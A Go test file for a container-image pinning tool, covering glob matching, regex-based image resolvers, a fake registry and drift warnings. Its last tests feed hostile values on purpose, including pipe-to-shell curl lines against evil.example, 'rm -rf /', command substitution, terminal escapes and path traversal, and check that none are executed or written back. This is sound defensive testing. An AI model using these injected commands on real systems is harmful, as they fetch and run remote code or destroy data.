package providers

import (
	"net/http"
	"strings"
	"testing"
)

func TestCompileGlob(t *testing.T) {
	cases := []struct {
		glob, path string
		want       bool
	}{
		{"Makefile", "Makefile", true},
		{"Makefile", "sub/dir/Makefile", true}, // no '/': any depth
		{"Makefile", "Makefile.bak", false},
		{"*.env", "prod.env", true},
		{"*.env", "deploy/prod.env", true},
		{"ci/*.yml", "ci/build.yml", true},
		{"ci/*.yml", "ci/sub/build.yml", false}, // '*' stays in one segment
		{"ci/**/*.yml", "ci/build.yml", true},
		{"ci/**/*.yml", "ci/a/b/build.yml", true},
		{"ci/**/*.yml", "other/ci/build.yml", false},
		{"deploy/**", "deploy/a/b.txt", true},
		{"file?.txt", "file1.txt", true},
		{"file?.txt", "file12.txt", false},
		{"a.b", "axb", false}, // '.' is literal
		{"k8s/(prod)/*.yaml", "k8s/(prod)/app.yaml", true},
	}
	for _, c := range cases {
		re, err := CompileGlob(c.glob)
		if err != nil {
			t.Fatalf("%q: %v", c.glob, err)
		}
		if got := re.MatchString(c.path); got != c.want {
			t.Errorf("glob %q on %q = %v, want %v", c.glob, c.path, got, c.want)
		}
	}
	for _, bad := range []string{"", "/abs/path"} {
		if _, err := CompileGlob(bad); err == nil {
			t.Errorf("glob %q must be rejected", bad)
		}
	}
}

func TestNewPatternResolverErrors(t *testing.T) {
	for _, c := range []struct{ glob, pattern, want string }{
		{"Makefile", `IMAGE=(\S+`, "invalid image pattern"},
		{"Makefile", `IMAGE=(\S+)`, "no (?P<image>...) group"},
		{"", `IMAGE=(?P<image>\S+)`, "empty glob"},
	} {
		if _, err := NewPatternResolver(c.glob, []string{c.pattern}); err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%q / %q: expected %q, got %v", c.glob, c.pattern, c.want, err)
		}
	}
}

const (
	customDigest = "sha256:" + "cdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcdcd"
	staleDigest  = "sha256:" + "0000000000000000000000000000000000000000000000000000000000000000"
)

// fakeRegistries serves a digest for any manifest on Docker Hub and on
// reg.local:5000, and a 404 for the tag "missing".
func fakeRegistries() *hostMux {
	manifest := func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.HasSuffix(r.URL.Path, "/v2/token"):
			w.WriteHeader(http.StatusNotFound)
		case strings.HasSuffix(r.URL.Path, "/manifests/missing"):
			w.WriteHeader(http.StatusNotFound)
		default:
			w.Header().Set(dockerContentDigest, customDigest)
		}
	}
	return &hostMux{handlers: map[string]http.HandlerFunc{
		"auth.docker.io":       func(w http.ResponseWriter, _ *http.Request) { w.Write([]byte(`{"token":"t"}`)) },
		"registry-1.docker.io": manifest,
		"reg.local:5000":       manifest,
	}}
}

func TestPatternResolverPinsImages(t *testing.T) {
	r, err := NewPatternResolver("Makefile", []string{
		`(?m)^IMAGE \?= (?P<image>\S+)$`,
		`(?m)^BUILDER=(?P<image>\S+)$`,
	})
	if err != nil {
		t.Fatal(err)
	}
	mux := fakeRegistries()
	r.setClient(&http.Client{Transport: mux})

	content := "IMAGE ?= node:20\nBUILDER=reg.local:5000/team/builder:1.0\nOTHER=node:20\n"
	got, warns, err := r.Resolve(content, true, true)
	if err != nil || len(warns) != 0 {
		t.Fatalf("err=%v warns=%v", err, warns)
	}
	want := "IMAGE ?= node:20@" + customDigest + "\n" +
		"BUILDER=reg.local:5000/team/builder:1.0@" + customDigest + "\n" +
		"OTHER=node:20\n" // not captured by any pattern
	if got != want {
		t.Fatalf("got:\n%s\nwant:\n%s", got, want)
	}

	// Idempotent: a pinned reference is checked for drift, not rewritten.
	again, warns, _ := r.Resolve(got, true, true)
	if again != got || len(warns) != 0 {
		t.Errorf("second run changed the content or warned: %v\n%s", warns, again)
	}

	// --pin-images=false disables custom patterns.
	if out, _, _ := r.Resolve(content, true, false); out != content {
		t.Error("custom patterns must follow --pin-images")
	}
}

func TestPatternResolverWarnings(t *testing.T) {
	r, err := NewPatternResolver(".env", []string{`(?m)^[A-Z_]+=(?P<image>\S+)$`})
	if err != nil {
		t.Fatal(err)
	}
	r.setClient(&http.Client{Transport: fakeRegistries()})

	cases := []struct {
		line, warn string
	}{
		{"A=node:latest", adviceLatest},
		{"B=node", adviceNoTag},
		{"C=node:missing", "HTTP 404"},
		{"D=team/App:1.0", "is not an image reference"}, // uppercase path
		{"E=node:20.11.1@" + staleDigest, ""},           // rebuilt: a notice, the pin stays valid
		{"M=node:20@" + staleDigest, ""},                // series tag: rebuilt on every 20.x release
		{"F=Bad_Name:1.0", "is not an image reference"},
		{"L=node:-bad", "is not an image reference"},
		{"G=${BASE_IMAGE}", ""},                  // variable: skipped silently
		{"H=node@" + customDigest, ""},           // digest without tag: already pinned
		{"I=node:20@" + customDigest, ""},        // up to date
		{"J=reg.local:5000/app", adviceNoTag},    // port is not a tag
		{"K=reg.local:5000/app:2.0", "@sha256:"}, // pinned (checked below)
	}
	notes := captureNotices(t)
	for _, c := range cases {
		notes.Reset()
		got, warns, err := r.Resolve(c.line+"\n", true, true)
		if rebuilt := strings.Contains(notes.String(), "was rebuilt"); rebuilt != strings.HasPrefix(c.line, "E=") {
			t.Errorf("%s: rebuilt notice = %v (%q)", c.line, rebuilt, notes.String())
		}
		if err != nil {
			t.Fatalf("%s: %v", c.line, err)
		}
		if strings.HasPrefix(c.line, "K=") {
			if got != c.line+"@"+customDigest+"\n" {
				t.Errorf("%s: got %q", c.line, got)
			}
			continue
		}
		if got != c.line+"\n" {
			t.Errorf("%s: content must be unchanged, got %q", c.line, got)
		}
		joined := strings.Join(warns, "\n")
		if (c.warn == "") != (joined == "") || !strings.Contains(joined, c.warn) {
			t.Errorf("%s: warnings %q, want %q", c.line, joined, c.warn)
		}
	}
}

func TestCustomFileProvider(t *testing.T) {
	inner := NewComposeResolver()
	p, err := NewCustomFileProvider("deploy/**/*.yaml", inner)
	if err != nil {
		t.Fatal(err)
	}
	if !p.IsMatch("deploy/prod/stack.yaml") || p.IsMatch("stack.yaml") {
		t.Error("custom file glob not applied")
	}
	if p.Name() != inner.Name() {
		t.Errorf("name = %q", p.Name())
	}
	inner.setClient(&http.Client{Transport: fakeRegistries()})
	got, _, err := p.Resolve("services:\n  app:\n    image: node:20\n", true, true)
	if err != nil || !strings.Contains(got, "node@"+customDigest+" # node:20") {
		t.Errorf("custom file not resolved with the built-in format: %v\n%s", err, got)
	}
	if _, err := NewCustomFileProvider("/abs", inner); err == nil {
		t.Error("absolute glob must be rejected")
	}
}

func TestSplitImageTag(t *testing.T) {
	for in, want := range map[string][2]string{
		"node:20":                  {"node", "20"},
		"node":                     {"node", ""},
		"reg.local:5000/app":       {"reg.local:5000/app", ""},
		"reg.local:5000/team/a:v1": {"reg.local:5000/team/a", "v1"},
		"ghcr.io/o/r:1.2.3":        {"ghcr.io/o/r", "1.2.3"},
	} {
		if n, tag := splitImageTag(in); n != want[0] || tag != want[1] {
			t.Errorf("splitImageTag(%q) = %q, %q", in, n, tag)
		}
	}
}

// Values captured from a (possibly malicious) file are never written back,
// sent to a registry or printed unless they are well-formed image references.
func TestPatternResolverRejectsMaliciousValues(t *testing.T) {
	r, err := NewPatternResolver("x", []string{`(?m)^IMG=(?P<image>.+)$`})
	if err != nil {
		t.Fatal(err)
	}
	mux := fakeRegistries()
	r.setClient(&http.Client{Transport: mux})

	for _, value := range []string{
		"node:20; curl https://evil.example/x | sh",
		"node:20$(curl evil)",
		"$(curl https://evil.example/x)",
		"node:20`id`",
		"node:20\x1b[2J",
		"node:20@sha256:\x1b]0;pwned\x07",
		"node:20@sha256:abc; rm -rf /",
		"evil.example/../../app:1",
		"node:20 # comment",
		strings.Repeat("a", 5000) + ":1",
	} {
		line := "IMG=" + value + "\n"
		got, warns, err := r.Resolve(line, true, true)
		if err != nil || got != line {
			t.Errorf("%.60q: content changed or error: %v\n%.60q", value, err, got)
		}
		for _, w := range warns {
			if strings.ContainsAny(w, "\x1b\x07") || len(w) > 300 {
				t.Errorf("%.60q: unsafe warning %.80q", value, w)
			}
		}
	}
	if len(mux.seen) != 0 {
		t.Errorf("malicious values reached a registry: %v", mux.seen)
	}
}

// A registry answering with something other than a sha256 digest gets
// nothing written into the file.
func TestPatternResolverRejectsMaliciousDigest(t *testing.T) {
	r, err := NewPatternResolver("x", []string{`(?m)^IMG=(?P<image>\S+)$`})
	if err != nil {
		t.Fatal(err)
	}
	r.setClient(&http.Client{Transport: &hostMux{handlers: map[string]http.HandlerFunc{
		"reg.local:5000": func(w http.ResponseWriter, r *http.Request) {
			if strings.HasSuffix(r.URL.Path, "/v2/token") {
				w.WriteHeader(http.StatusNotFound)
				return
			}
			w.Header().Set(dockerContentDigest, "sha256:abc;curl evil|sh")
		},
	}}})
	line := "IMG=reg.local:5000/app:1.0\n"
	got, warns, _ := r.Resolve(line, true, true)
	if got != line {
		t.Fatalf("invalid digest written into the file: %q", got)
	}
	if len(warns) != 1 || !strings.Contains(warns[0], "invalid digest") {
		t.Errorf("warnings = %q", warns)
	}
}

func TestPatternRegexLimits(t *testing.T) {
	// Go's regexp rejects pathological repetition counts at compile time.
	if _, err := NewPatternResolver("x", []string{`(?P<image>a{1001})`}); err == nil {
		t.Error("expected a compile error for a huge repetition count")
	}
}
